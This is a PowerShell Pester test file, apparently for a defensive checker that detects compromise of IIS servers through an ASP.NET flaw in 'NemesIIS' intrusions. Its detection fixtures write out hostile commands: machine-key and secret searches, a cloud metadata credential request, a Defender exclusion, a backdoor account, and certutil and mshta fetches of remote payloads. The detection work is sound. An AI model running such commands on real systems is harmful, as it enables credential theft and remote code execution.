        $root = Join-Path $TestDrive 'nologs'
        New-Evidence -Root $root -Outcome 'clean'
        $old = Get-ChildItem -LiteralPath (Join-Path $root 'LogFiles/W3SVC1') -Filter '*.log' | Select-Object -First 1
        $old.LastWriteTimeUtc = [datetime]'2026-10-01'
        $config = Join-Path $root 'applicationHost.config'
        Set-Content -LiteralPath $config -Value ('<configuration><system.applicationHost><sites><site name="A" id="1"><logFile enabled="false" /></site><site name="B" id="2"><logFile logTargetW3C="ETW" /></site><siteDefaults><logFile directory="{0}" /></siteDefaults></sites><log centralLogFileMode="CentralBinary" /></system.applicationHost><system.webServer><globalModules><add name="StaticFileModule" /></globalModules></system.webServer><location path="B/admin"><system.webServer><httpLogging dontLog="true" /></system.webServer></location></configuration>' -f (Join-Path $root 'LogFiles'))
        $run = Invoke-Check -Root $root
        $run.Exit | Should -Be 0
        $run.Report.IisLogsExamined | Should -BeFalse
        $detail = @($run.Report.Coverage | Where-Object { $_.Source -eq 'IIS logs' })[0].Detail
        $detail | Should -Match '^Not examined'
        $detail | Should -Match 'HTTP Logging is not installed'
        $detail | Should -Match 'disabled for sites: A'
        $detail | Should -Match 'ETW only, not to files: B'
        $detail | Should -Match 'switched off for B/admin'
        $detail | Should -Match 'central binary logging'
        $detail | Should -Match 'newest log file .* was last written 2026-10-01'
        $run.Text | Should -Match 'IIS logs were NOT examined'
        $run.Text | Should -Match 'RESULT: NO_EVIDENCE .*\| IIS logs: not examined'
    }

    It 'says so when the log folder does not exist' {
        $root = Join-Path $TestDrive 'nofolder'
        New-Evidence -Root $root -Outcome 'clean'
        Remove-Item -LiteralPath (Join-Path $root 'LogFiles') -Recurse -Force
        $run = Invoke-Check -Root $root
        @($run.Report.Coverage | Where-Object { $_.Source -eq 'IIS logs' })[0].Detail | Should -Match 'LogFiles does not exist'
    }
}

Describe 'Attacker commands' {
    It 'recognises <Name>' -ForEach @(
        @{ Name = 'the scanner check marker'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c echo NEMESIIS-RCE:ab12 & whoami'; Expected = 'exploit marker' }
        @{ Name = 'an arithmetic canary'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c whoami&echo RCE:&set /a 76275764-1'; Expected = 'arithmetic canary' }
        @{ Name = 'a four-digit sum canary'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c set /a 1234+5678 > C:\Windows\Temp\abc.txt'; Expected = 'arithmetic canary' }
        @{ Name = 'output redirected to a marker file'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c ipconfig > C:\Windows\TEMP\o_ab12cd.txt 2>&1'; Expected = 'payload marker file' }
        @{ Name = 'output redirected to a KB file'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c whoami > C:\Windows\Temp\KB5049981.tmp'; Expected = 'payload marker file' }
        @{ Name = 'a machine-key search'; Image = 'C:\Windows\System32\findstr.exe'; Command = 'findstr /si /m "connectionString machineKey" C:\inetpub\wwwroot\*'; Expected = 'machine keys' }
        @{ Name = 'a registry query for auto-generated keys'; Image = 'C:\Windows\System32\reg.exe'; Command = 'reg query "HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys" /s'; Expected = 'auto-generated machine keys' }
        @{ Name = 'machineKey decryption'; Image = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\aspnet_regiis.exe'; Command = 'aspnet_regiis -pdf system.web/machineKey C:\inetpub\wwwroot'; Expected = 'decryption of the machineKey' }
        @{ Name = 'a machineKey read through appcmd'; Image = 'C:\Windows\System32\inetsrv\appcmd.exe'; Command = 'appcmd list config /section:machineKey'; Expected = 'machineKey configuration' }
        @{ Name = 'a marker broken up with a caret'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c echo NEMESIIS-^CHK & whoami & hostname'; Expected = 'exploit marker' }
        @{ Name = 'a command wrapper marker'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd.exe /c (ipconfig) > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END>>%TEMP%\o'; Expected = 'exploit marker' }
        @{ Name = 'a machine key read through reflection'; Image = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; Command = "powershell -nop -c `"Add-Type -AssemblyName System.Web;`$k=[System.Web.Configuration.WebConfigurationManager]::GetSection('system.web/machineKey')`""; Expected = 'running application' }
        @{ Name = 'a search for secrets'; Image = 'C:\Windows\System32\findstr.exe'; Command = 'findstr /si /m "connectionString AWS_SECRET_ACCESS_KEY DATABASE_URL" C:\inetpub\*.config'; Expected = 'application secrets|machine keys' }
        @{ Name = 'a cloud metadata request'; Image = 'C:\Windows\System32\curl.exe'; Command = 'curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/'; Expected = 'cloud instance credentials' }
        @{ Name = 'a Defender exclusion'; Image = 'C:\ProgramData\pwsh.exe'; Command = 'pwsh.exe -c Add-MpPreference -ExclusionPath C:\ProgramData\netsvc'; Expected = 'Defender exclusion' }
        @{ Name = 'a new local account'; Image = 'C:\Windows\System32\net.exe'; Command = 'net user svc_iisa1b2c3 Pass123! /add'; Expected = 'local account' }
        @{ Name = 'an account added to a group'; Image = 'C:\Windows\System32\net.exe'; Command = 'net localgroup "Remote Desktop Users" svc_iisa1b2c3 /add'; Expected = 'local account' }
        @{ Name = 'a site archived with tar'; Image = 'C:\Windows\System32\tar.exe'; Command = 'tar -cf C:\Windows\Temp\s.tar -C C:\inetpub\wwwroot --exclude=*.dll .'; Expected = 'archived with tar' }
        @{ Name = 'a certutil download'; Image = 'C:\Windows\System32\certutil.exe'; Command = 'certutil -urlcache -split -f http://203.0.113.9/install-1.bat'; Expected = 'certutil' }
        @{ Name = 'a remote HTA'; Image = 'C:\Windows\System32\mshta.exe'; Command = 'mshta http://203.0.113.9:9099/inst1234.hta'; Expected = 'HTA' }
    ) {
        Get-NemesIISCommandFinding -Image $Image -CommandLine $Command | Should -Match $Expected
    }

    It 'ignores <Name>' -ForEach @(
        @{ Name = 'an ordinary command'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c dir C:\inetpub' }
        @{ Name = 'set /a on a small number'; Image = 'C:\Windows\System32\cmd.exe'; Command = 'cmd /c set /a 1+2' }
        @{ Name = 'a findstr without key terms'; Image = 'C:\Windows\System32\findstr.exe'; Command = 'findstr /i error C:\logs\app.log' }
        @{ Name = 'a registry query elsewhere'; Image = 'C:\Windows\System32\reg.exe'; Command = 'reg query HKLM\SOFTWARE\Microsoft\Windows' }
        @{ Name = 'only an image'; Image = 'C:\Windows\System32\whoami.exe'; Command = '' }
        @{ Name = 'tar listing an archive'; Image = 'C:\Windows\System32\tar.exe'; Command = 'tar -tf C:\backup\site.tar' }
        @{ Name = 'certutil verifying a certificate'; Image = 'C:\Windows\System32\certutil.exe'; Command = 'certutil -verify C:\certs\site.cer' }
        @{ Name = 'a local mshta file'; Image = 'C:\Windows\System32\mshta.exe'; Command = 'mshta C:\tools\setup.hta' }
    ) {
        Get-NemesIISCommandFinding -Image $Image -CommandLine $Command | Should -Be ''
    }
}

Describe 'Compiler evidence' {
    It 'matches a compile inside the time an exploit request took, and none outside it' {
        $requests = @(
            [pscustomobject]@{ TimeUtc = '2026-12-09 09:00:10'; TimeTakenMs = '3350'; Status = '500' }
            [pscustomobject]@{ TimeUtc = '2026-12-09 10:00:00'; TimeTakenMs = '12'; Status = '404' }
            [pscustomobject]@{ TimeUtc = ''; TimeTakenMs = ''; Status = '200' }
        )
        $compiles = @((ConvertFrom-NemesIISUtcText -Text '2026-12-09 09:00:07'), (ConvertFrom-NemesIISUtcText -Text '2026-12-09 09:59:00'))
        $found = @(Measure-NemesIISCompileMatch -Request $requests -Compile $compiles)
        $found.Count | Should -Be 1
        $found[0].Status | Should -Be '500'
        @(Measure-NemesIISCompileMatch -Request $requests -Compile @()).Count | Should -Be 0
    }

    It 'matches a WinSxS read followed by a compile within ten seconds' {
        $reads = @((ConvertFrom-NemesIISUtcText -Text '2026-12-09 09:00:00'), (ConvertFrom-NemesIISUtcText -Text '2026-12-09 11:00:00'))
        $compiles = @((ConvertFrom-NemesIISUtcText -Text '2026-12-09 09:00:04'), (ConvertFrom-NemesIISUtcText -Text '2026-12-09 11:00:30'))
        @(Measure-NemesIISCarrierCompile -Read $reads -Compile $compiles).Count | Should -Be 1
    }

    It 'recognises the WinSxS webadmin page in an event path' {
        Test-NemesIISCarrierPath -Path 'C:\Windows\WinSxS\amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.00002.0_none_00000000000000b2\default.aspx' | Should -BeTrue
        Test-NemesIISCarrierPath -Path 'C:\inetpub\wwwroot\default.aspx' | Should -BeFalse
    }
}

Describe 'Persistence' {
    BeforeAll {
        $script:Tree = Join-Path $TestDrive 'host'
        foreach ($folder in @('wwwroot/aspnet_client/system_web', 'wwwroot/_vti_bin', 'Windows/Temp', 'ProgramData/netsvc', 'Users/web/AppData/Local/Temp/EdgeComponentStaging', 'Startup', 'Tasks/Microsoft', 'clean/wwwroot', 'clean/Temp', 'clean/Tasks')) {
            New-Item -ItemType Directory -Force -Path (Join-Path $script:Tree $folder) | Out-Null
        }
        Set-Content -LiteralPath (Join-Path $script:Tree 'wwwroot/aspnet_client/system_web/_vti_a1b2c3.aspx') -Value '<%@ Page %>'
        Set-Content -LiteralPath (Join-Path $script:Tree 'wwwroot/_vti_bin/_vti_inf.html') -Value 'FrontPage'
        Set-Content -LiteralPath (Join-Path $script:Tree 'wwwroot/new.aspx') -Value '<%@ Page %>'
        Set-Content -LiteralPath (Join-Path $script:Tree 'Windows/Temp/gp.exe') -Value 'x'
        Set-Content -LiteralPath (Join-Path $script:Tree 'Windows/Temp/1a2b3c4d_svc.cmd') -Value 'x'
        Set-Content -LiteralPath (Join-Path $script:Tree 'Startup/MicrosoftEdgeUpdate.cmd') -Value 'x'
        Set-Content -LiteralPath (Join-Path $script:Tree 'Tasks/MicrosoftEdgeUpdateTaskA1B2') -Value 'x'
        Set-Content -LiteralPath (Join-Path $script:Tree 'Tasks/MicrosoftEdgeUpdateTaskMachineCore{B1C2D3E4-0000-0000-0000-000000000000}') -Value 'x'
        Set-Content -LiteralPath (Join-Path $script:Tree 'clean/wwwroot/default.aspx') -Value 'x'
        Set-Content -LiteralPath (Join-Path $script:Tree 'clean/Tasks/MicrosoftEdgeUpdateTaskMachineUA') -Value 'x'
        (Get-Item -LiteralPath (Join-Path $script:Tree 'clean/wwwroot/default.aspx')).CreationTimeUtc = [datetime]'2025-01-01'
    }

    It 'finds each reported artifact and nothing that only looks alike' {
        $found = Find-NemesIISPersistence -WebRoot @((Join-Path $script:Tree 'wwwroot')) -WindowsTemp (Join-Path $script:Tree 'Windows/Temp') `
            -ProgramData (Join-Path $script:Tree 'ProgramData') -StartupDir @((Join-Path $script:Tree 'Startup')) `
            -TempDir @((Join-Path $script:Tree 'Users/web/AppData/Local/Temp')) -TaskDir (Join-Path $script:Tree 'Tasks') `
            -DefenderExclusion @('C:\ProgramData\netsvc', 'C:\Backups') -SinceUtc ([datetime]'2026-12-01')
        @($found.Artifacts | ForEach-Object { '{0} | {1}' -f $_.Kind, (Split-Path $_.Path -Leaf) } | Sort-Object) | Should -Be @(
            'attacker tool in Windows Temp | gp.exe',
            'cryptominer folder | netsvc',
            'Microsoft Defender exclusion for the cryptominer folder | netsvc',
            'persistence script | 1a2b3c4d_svc.cmd',
            'persistence script in a Startup folder | MicrosoftEdgeUpdate.cmd',
            'scheduled task named like the backdoor''s | MicrosoftEdgeUpdateTaskA1B2',
            'staging folder of a Python backdoor | EdgeComponentStaging',
            'web shell named like those dropped in NemesIIS intrusions | _vti_a1b2c3.aspx'
        )
        @($found.RecentPages | ForEach-Object { Split-Path $_.Path -Leaf }) | Should -Be @('new.aspx')
    }

    It 'finds the tooling Acronis TRU reported, and not a lone WinUpdate task' {
        $root = Join-Path $TestDrive 'acronis'
        foreach ($folder in @('ProgramData/.k-151.2.181.218_443', 'ProgramData/b', 'Windows/Temp/hdbnljaf-0a1b2c3d', 'Temp/W12345', 'Temp/W999', 'Startup', 'Tasks', 'quiet/Tasks')) {
            New-Item -ItemType Directory -Force -Path (Join-Path $root $folder) | Out-Null
        }
        foreach ($file in @('ProgramData/winsvc.exe', 'ProgramData/pwsh.exe', 'Windows/Temp/p.ps1', 'Windows/Temp/rb.ps1', 'Windows/Temp/nc64.exe', 'Temp/W12345/zoom.exe', 'Temp/W12345/WINMM.dll',
                'Temp/W999/zoom.exe', 'Startup/WinComponent.lnk', 'Tasks/WinComponent', 'Tasks/WinWatchdog', 'Tasks/WinUpdate', 'quiet/Tasks/WinUpdate')) {
            Set-Content -LiteralPath (Join-Path $root $file) -Value 'x'
        }
        $found = Find-NemesIISPersistence -WindowsTemp (Join-Path $root 'Windows/Temp') -ProgramData (Join-Path $root 'ProgramData') `
            -TempDir @((Join-Path $root 'Temp')) -StartupDir @((Join-Path $root 'Startup')) -TaskDir (Join-Path $root 'Tasks') -SinceUtc ([datetime]'2026-12-01') `
            -RunValue @('HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\WinComponent', 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealth') `
            -LocalAccount @('Administrator', 'svc_iisa1b2c3', 'svc_iis_backup')
        @($found.Artifacts | ForEach-Object { '{0} | {1}' -f $_.Kind, (Split-Path $_.Path -Leaf) } | Sort-Object) | Should -Be @(
            'attacker tool in ProgramData | pwsh.exe',
            'attacker tool in ProgramData | winsvc.exe',
            'attacker tool in Windows Temp | nc64.exe',
            'attacker tool in Windows Temp | p.ps1',
            'attacker tool in Windows Temp | rb.ps1',
            'cryptominer folder | .k-151.2.181.218_443',
            'local account named like those created in NemesIIS intrusions | svc_iisa1b2c3',
            'persistence script in a Startup folder | WinComponent.lnk',
            'Run value of the self-reinstalling implant | WinComponent',
            'scheduled task of the self-reinstalling implant | WinComponent',
            'scheduled task of the self-reinstalling implant | WinUpdate',
            'scheduled task of the self-reinstalling implant | WinWatchdog',
            'signed zoom.exe beside a WINMM.dll it side-loads | W12345',
            'working folder of the password stealer | hdbnljaf-0a1b2c3d'
        )
        @((Find-NemesIISPersistence -TaskDir (Join-Path $root 'quiet/Tasks') -SinceUtc ([datetime]'2026-12-01')).Artifacts).Count | Should -Be 0
    }

    It 'finds nothing on a clean host' {
        $found = Find-NemesIISPersistence -WebRoot @((Join-Path $script:Tree 'clean/wwwroot')) -WindowsTemp (Join-Path $script:Tree 'clean/Temp') `
            -TaskDir (Join-Path $script:Tree 'clean/Tasks') -DefenderExclusion @('C:\Backups') -SinceUtc ([datetime]'2026-12-01')
        @($found.Artifacts).Count | Should -Be 0
        @($found.RecentPages).Count | Should -Be 0
    }

    It 'treats a small KB<digits>.tmp in Windows Temp as a marker file, and a large one as not' {
        $temp = New-Item -ItemType Directory -Force -Path (Join-Path $TestDrive 'kbtemp')
        Set-Content -LiteralPath (Join-Path $temp 'KB5049981.tmp') -Value 'nt authority\network service'
        [System.IO.File]::WriteAllBytes((Join-Path $temp 'KB5049982.tmp'), (New-Object byte[] 70000))
        @(Find-NemesIISMarkerFile -Directory $temp -SinceUtc ([datetime]'2000-01-01') | ForEach-Object { Split-Path $_.Path -Leaf }) | Should -Be @('KB5049981.tmp')
    }
}

Describe 'Fix opt-out' {
    It 'finds <Name>' -ForEach @(
        @{ Name = 'the appSettings opt-out'; Xml = '<configuration><appSettings><add key="aspnet:UseLegacySuspiciousPhysicalPathCheck" value="True" /></appSettings></configuration>'; Count = 1 }
        @{ Name = 'the AppContext switch in appSettings'; Xml = '<configuration><appSettings><add key="AppContext.SetSwitch:Switch.System.Web.UseLegacySuspiciousPhysicalPathCheck" value="true" /></appSettings></configuration>'; Count = 1 }
        @{ Name = 'the AppContext switch in runtime overrides'; Xml = '<configuration><runtime><AppContextSwitchOverrides value="Switch.A=false;Switch.System.Web.UseLegacySuspiciousPhysicalPathCheck=true" /></runtime></configuration>'; Count = 1 }
        @{ Name = 'nothing when the opt-out is false'; Xml = '<configuration><appSettings><add key="aspnet:UseLegacySuspiciousPhysicalPathCheck" value="false" /></appSettings></configuration>'; Count = 0 }
        @{ Name = 'nothing in a file that cannot be parsed'; Xml = '<configuration><appSettings>'; Count = 0 }
    ) {
        $file = Join-Path $TestDrive ('optout-{0}.config' -f [guid]::NewGuid())
        Set-Content -LiteralPath $file -Value $Xml
        @(Find-NemesIISLegacyPathSwitch -ConfigFile @($file, (Join-Path $TestDrive 'missing.config')) -RegistryValue @{}).Count | Should -Be $Count
    }

    It 'finds the registry switch' {
        @(Find-NemesIISLegacyPathSwitch -ConfigFile @() -RegistryValue @{ 'HKLM:\SOFTWARE\Microsoft\.NETFramework\AppContext' = 'true' }).Count | Should -Be 1
    }

    It 'reports a patched host with an opt-out as weakened, and Attention mode cannot confirm it' {
        $state = New-HostState -Build '4.8.4813.0' -Pending $false
        $state | Add-Member -NotePropertyName 'LegacyPathSwitches' -NotePropertyValue @([pscustomobject]@{ Where = 'web.config'; Setting = 'aspnet:UseLegacySuspiciousPhysicalPathCheck' })
        Get-NemesIISPatchAdvice -HostState $state | Should -Be 'weakened'
        Get-NemesIISExitCode -Verdict 'NO_EVIDENCE' -Mode 'Attention' -PatchState 'Weakened' | Should -Be 6
    }
}

Describe 'New evidence in the verdict' {
    It 'grades <Name> as <Expected>' -ForEach @(
        @{ Name = 'persistence alone'; Values = @{ Persistence = 1 }; Expected = 'COMPROMISED' }
        @{ Name = 'an attacker command alone'; Values = @{ CommandFindings = 1 }; Expected = 'COMPROMISED' }
        @{ Name = 'a compiled exploit request'; Values = @{ CompiledRequests = 1; Attempts = 1 }; Expected = 'LIKELY_COMPROMISED' }
        @{ Name = 'a compiled request with a marker file'; Values = @{ CompiledRequests = 1; Attempts = 1; MarkerFiles = 1 }; Expected = 'COMPROMISED' }
        @{ Name = 'a WinSxS read alone'; Values = @{ CarrierReads = 1 }; Expected = 'SUSPECTED' }
    ) {
        Get-NemesIISVerdict @Values | Should -Be $Expected
    }
}

Describe 'Windows Update errors' {
    It 'explains <Code>' -ForEach @(
        @{ Code = '0x80072F8F'; Expected = 'date and time, TLS 1.2' }
        @{ Code = '0x80072ee2'; Expected = 'timed out' }
        @{ Code = '0x8024002E'; Expected = 'blocked by policy' }
        @{ Code = '0x80070005'; Expected = 'access was denied' }
    ) {
        Get-NemesIISUpdateErrorHint -Text ('Exception from HRESULT: ' + $Code) | Should -Match $Expected
    }

    It 'adds nothing for an error it does not know' {
        Get-NemesIISUpdateErrorHint -Text 'Exception from HRESULT: 0x80004005' | Should -Be ''
        Get-NemesIISUpdateErrorHint -Text 'no code here' | Should -Be ''
    }
}

Describe 'Collected evidence' {
    Context 'from a host where injected code ran' {
        BeforeAll {
            $script:Root = Join-Path $TestDrive 'executed'
            New-Evidence -Root $script:Root -Outcome 'executed'
            $script:Run = Invoke-Check -Root $script:Root -Extra @('-Patch')
        }

        It 'reports compromise and says twice that patching will not fix it' {
            $script:Run.Exit | Should -Be 4
            $script:Run.Report.Verdict | Should -Be 'COMPROMISED'
            $script:Run.Report.PatchingWillNotRemediate | Should -BeTrue
            ([regex]::Matches($script:Run.Text, 'PATCHING WILL NOT FIX THIS HOST')).Count | Should -BeGreaterOrEqual 2
        }

        It 'gives the warning a banner line of its own' {
            $script:Run.Text | Should -Match '(?m)^#  PATCHING WILL NOT FIX THIS HOST\. +#\r?$'
            $script:Run.Text | Should -Match '(?m)^#  VERDICT: COMPROMISED\. Injected code ran on this host through CVE-2026-142748\. +#\r?$'
        }

        It 'refuses to patch' {
            $script:Run.Text | Should -Match 'REFUSED\. This host is compromised'
            $script:Run.Report.Patch.Attempted | Should -BeFalse
        }

        It 'ties each logged request to its outcome and ignores older and ordinary requests' {
            $script:Run.Report.LogRequestTotal | Should -Be 4
            $script:Run.Report.LogRequestsByStatus.'200' | Should -Be 2
            $script:Run.Report.LogRequestsByStatus.'404' | Should -Be 1
            $script:Run.Report.LogRequestsByStatus.'500' | Should -Be 1
            $ran = @($script:Run.Report.LogRequests | Where-Object { $_.Status -eq '200' } | Sort-Object TimeUtc)
            $ran[0].Forwarded | Should -Be '192.0.2.61'
            $ran[0].TimeTakenMs | Should -Be '3350'
            $ran[0].Capability | Should -Be 'command execution, out-of-band input'
            $ran[1].Client | Should -Be '192.0.2.71'
        }

        It 'finds pages compiled through the exploit and what they did' {
            $found = @($script:Run.Report.CompiledArtifacts | Sort-Object Path | ForEach-Object { '{0} | {1} | {2}' -f (Split-Path $_.Path -Leaf), $_.Indicators, $_.Capability })
            $found | Should -Be @(
                'App_Web_default.aspx.bbbb2222.z9y8x7w6.dll | hackedhacked marker | marker only',
                'App_Web_default.aspx.cccc3333.m5n6b7v8.dll | NEMESIIS-R marker | command execution',
                'default.aspx.bbbb2222.compiled | WinSxS webadmin page, injection prefix | '
            )
        }

        It 'finds only the marker file with the payload''s naming' {
            @($script:Run.Report.MarkerFiles | ForEach-Object { Split-Path $_.Path -Leaf }) | Should -Be @('o_Ab12Cd.txt')
        }

        It 'lists what to rotate without revealing any secret' {
            $script:Run.Text | Should -Match 'Application pool account to reset: EXAMPLE\\svc-web'
            $script:Run.Text | Should -Match 'connection strings, machine key, password-like settings'
            foreach ($secret in @('fixture-pool-secret', 'fixture-db-secret', 'fixture-key')) {
                $script:Run.Text | Should -Not -Match $secret
                $script:Run.Json | Should -Not -Match $secret
            }
        }

        It 'notes a known source as context' {
            $script:Run.Report.KnownSources.'91.224.92.155'.Requests | Should -Be 1
        }

        It 'prints attacker text without its separator characters' {
            $script:Run.Text | Should -Not -Match ([string][char]0x2028)
        }
    }

    Context 'from a host whose only evidence is a 200 in the log' {
        It 'reports likely compromise, warns about patching and refuses to patch' {
            $root = Join-Path $TestDrive 'answered'
            New-Evidence -Root $root -Outcome 'answered'
            $run = Invoke-Check -Root $root -Extra @('-Patch')
            $run.Exit | Should -Be 3
            $run.Report.Verdict | Should -Be 'LIKELY_COMPROMISED'
            $run.Report.PatchingWillNotRemediate | Should -BeTrue
            $run.Report.CompiledArtifacts.Count | Should -Be 0
            $run.Text | Should -Match '(?m)^#  IF IT IS COMPROMISED, PATCHING WILL NOT FIX IT\. +#\r?$'
            $run.Text | Should -Match 'REFUSED\. This host is likely compromised'
            $run.Text | Should -Match 'Application pool account to reset'
        }
    }

    Context 'from a host that was only attempted' {
        It 'reports the attempts and, without a patch state, asks the reader to confirm the fix' {
            $root = Join-Path $TestDrive 'attempted'
            New-Evidence -Root $root -Outcome 'attempted'
            $run = Invoke-Check -Root $root
            $run.Exit | Should -Be 1
            $run.Report.Verdict | Should -Be 'TARGETED'
            $run.Report.LogRequestTotal | Should -Be 2
            $run.Report.PatchingWillNotRemediate | Should -BeFalse
            $run.Text | Should -Not -Match 'PATCHING WILL NOT FIX'
            $run.Text | Should -Match 'Confirm the fix is installed'
            $run.Text | Should -Not -Match 'Patch now'
            $run.Text | Should -Match 'A 404, 400 or 500 does not prove a request failed'
        }
    }

    Context 'run as a remote-management tool would run it' {
        It 'alerts on a targeted host, an unconfirmed patch state and a compromised host' {
            $attempted = Join-Path $TestDrive 'rmm-attempted'
            New-Evidence -Root $attempted -Outcome 'attempted'
            (Invoke-Check -Root $attempted -Extra @('-Brief', '-ExitCodeMode', 'Attention')).Exit | Should -Be 1
            $clean = Join-Path $TestDrive 'rmm-clean'
            New-Evidence -Root $clean -Outcome 'clean'
            (Invoke-Check -Root $clean -Extra @('-Brief', '-ExitCodeMode', 'Attention')).Exit | Should -Be 6
            $executed = Join-Path $TestDrive 'rmm-executed'
            New-Evidence -Root $executed -Outcome 'executed'
            (Invoke-Check -Root $executed -Extra @('-Brief', '-ExitCodeMode', 'Attention')).Exit | Should -Be 4
        }

        It 'keeps a heavy report within the budget with the verdict at both ends' {
            $root = Join-Path $TestDrive 'heavy'
            New-Evidence -Root $root -Outcome 'executed'
            Add-HeavyEvidence -Root $root
            $full = Invoke-Check -Root $root
            [System.Text.Encoding]::UTF8.GetByteCount($full.Text) | Should -BeGreaterThan 10240
            $brief = Invoke-Check -Root $root -Extra @('-Brief', '-ExitCodeMode', 'Attention')
            $brief.Exit | Should -Be 4
            [System.Text.Encoding]::UTF8.GetByteCount($brief.Text) | Should -BeLessOrEqual 8192
            $lines = @($brief.Text -split '\r?\n' | Where-Object { $_.Trim() })
            $lines[0] | Should -Match '^RESULT: COMPROMISED \| exploit requests: 304 \('
            $lines[-1] | Should -Match '^RESULT: COMPROMISED .*\| coverage: incomplete$'
            $brief.Text | Should -Match 'PATCHING WILL NOT FIX THIS HOST'
            $brief.Text | Should -Not -Match 'fixture-heavy-secret'
            # The compact report fits by itself; dropping lines is only a safety net.
            $brief.Text | Should -Not -Match 'lines omitted'
            $brief.Text | Should -Match '\.\.\. and 299 more answered 200'
            $brief.Text | Should -Match 'Application pool accounts to reset \(30\): .*, and 27 more'
            $brief.Report.LogRequestTotal | Should -Be 304
            @($brief.Report.MarkerFiles).Count | Should -Be 41
        }

        It 'still reaches its verdict when the report file cannot be written' {
            $root = Join-Path $TestDrive 'unwritable'
            New-Evidence -Root $root -Outcome 'attempted'
            $blocker = Join-Path $root 'not-a-folder'
            Set-Content -LiteralPath $blocker -Value 'a file where a folder should be'
            $arguments = @('-NoLogo', '-NoProfile', '-File', $script:Check, '-Offline', '-Since', '2026-12-01', '-AspNetTempPath', (Join-Path $root 'Temporary ASP.NET Files'),
                '-WindowsTempPath', (Join-Path $root 'Temp'), '-AppHostConfigPath', (Join-Path $root 'applicationHost.config'), '-JsonPath', (Join-Path $blocker 'report.json'))
            $text = (& (Get-Process -Id $PID).Path @arguments *>&1 | Out-String)
            $LASTEXITCODE | Should -Be 1
            $text | Should -Match 'The JSON report could not be written'
            $text | Should -Match 'RESULT: TARGETED'
        }

        It 'creates a missing folder for the report file' {
            $root = Join-Path $TestDrive 'newfolder'
            New-Evidence -Root $root -Outcome 'clean'
            $target = Join-Path $root 'reports/nested/report.json'
            $arguments = @('-NoLogo', '-NoProfile', '-File', $script:Check, '-Offline', '-Since', '2026-12-01', '-AspNetTempPath', (Join-Path $root 'Temporary ASP.NET Files'),
                '-WindowsTempPath', (Join-Path $root 'Temp'), '-AppHostConfigPath', (Join-Path $root 'applicationHost.config'), '-JsonPath', $target)
            $null = & (Get-Process -Id $PID).Path @arguments *>&1
            $LASTEXITCODE | Should -Be 0
            (Get-Content -LiteralPath $target -Raw | ConvertFrom-Json).Verdict | Should -Be 'NO_EVIDENCE'
        }
    }

    Context 'from a host with a web shell and an opt-out of the fix' {
        It 'reports compromise from the web shell alone, refuses to patch and shows the opt-out' {
            $root = Join-Path $TestDrive 'webshell'
            New-Evidence -Root $root -Outcome 'attempted'
            $client = New-Item -ItemType Directory -Force -Path (Join-Path $root 'wwwroot/aspnet_client/system_web')
            Set-Content -LiteralPath (Join-Path $client '_vti_0f9e8d.aspx') -Value '<%@ Page %>'
            Set-Content -LiteralPath (Join-Path $root 'wwwroot/web.config') -Value '<configuration><appSettings><add key="aspnet:UseLegacySuspiciousPhysicalPathCheck" value="true" /></appSettings></configuration>'
            $run = Invoke-Check -Root $root -Extra @('-Patch')
            $run.Exit | Should -Be 4
            $run.Report.Verdict | Should -Be 'COMPROMISED'
            @($run.Report.Persistence).Count | Should -Be 1
            $run.Text | Should -Match 'These survive patching'
            $run.Text | Should -Match 'REFUSED\. This host is compromised'
            $run.Text | Should -Match 'FIX OPT-OUT'
            $run.Text | Should -Match 'aspnet:UseLegacySuspiciousPhysicalPathCheck'
            $run.Text | Should -Match '\| persistence: 1'
        }
    }

    Context 'with nothing to examine' {
        It 'reaches no verdict rather than a clean one' {
            $text = (& (Get-Process -Id $PID).Path -NoLogo -NoProfile -File $script:Check -Offline *>&1 | Out-String)
            $LASTEXITCODE | Should -Be 10
            $text | Should -Match 'No verdict was reached'
            $text | Should -Not -Match 'NO EVIDENCE FOUND'
            $text = (& (Get-Process -Id $PID).Path -NoLogo -NoProfile -File $script:Check -Offline -Brief -ExitCodeMode Attention *>&1 | Out-String)
            $LASTEXITCODE | Should -Be 10
            $text | Should -Match 'RESULT: NO VERDICT'
        }
    }

    Context 'from a host with nothing to find' {
        It 'reports no evidence and says that is not proof' {
            $root = Join-Path $TestDrive 'clean'
            New-Evidence -Root $root -Outcome 'clean'
            $run = Invoke-Check -Root $root
            $run.Exit | Should -Be 0
            $run.Report.Verdict | Should -Be 'NO_EVIDENCE'
            $run.Report.CoverageIncomplete | Should -BeTrue
            $run.Text | Should -Match 'not proof of a clean host'
        }
    }
}

Describe 'CVE-2026-105519 Windows fix' {
    It 'carries a parseable row for each platform in the advisory' {
        $script:NemesIISWindowsFixTable.Count | Should -Be 12
        foreach ($row in $script:NemesIISWindowsFixTable) {
            $row.Kb | Should -Match '^\d{7}$'
            { [version]$row.Fixed } | Should -Not -Throw
            if ($row.HotpatchKb) { [version]$row.HotpatchFixed | Should -BeLessThan ([version]$row.Fixed) }
        }
    }

    It 'reports <State> for <Name>' -ForEach @(
        @{ Name = 'Server 2022 on the December 8 update'; Platform = 'Windows Server 2022'; Family = '4.8'; V4 = '4.8.4813.0'; Os = '10.0.20348.6016'; Kb = $null; State = 'Vulnerable'; Required = @('5143584') }
        @{ Name = 'Server 2022 on the out-of-band update'; Platform = 'Windows Server 2022'; Family = '4.8'; V4 = '4.8.4813.0'; Os = '10.0.20348.6019'; Kb = $null; State = 'Patched'; Required = @() }
        @{ Name = 'Server 2022 missing both fixes'; Platform = 'Windows Server 2022'; Family = '4.8'; V4 = '4.8.4812.0'; Os = '10.0.20348.6016'; Kb = $null; State = 'Vulnerable'; Required = @('5137287', '5143584') }
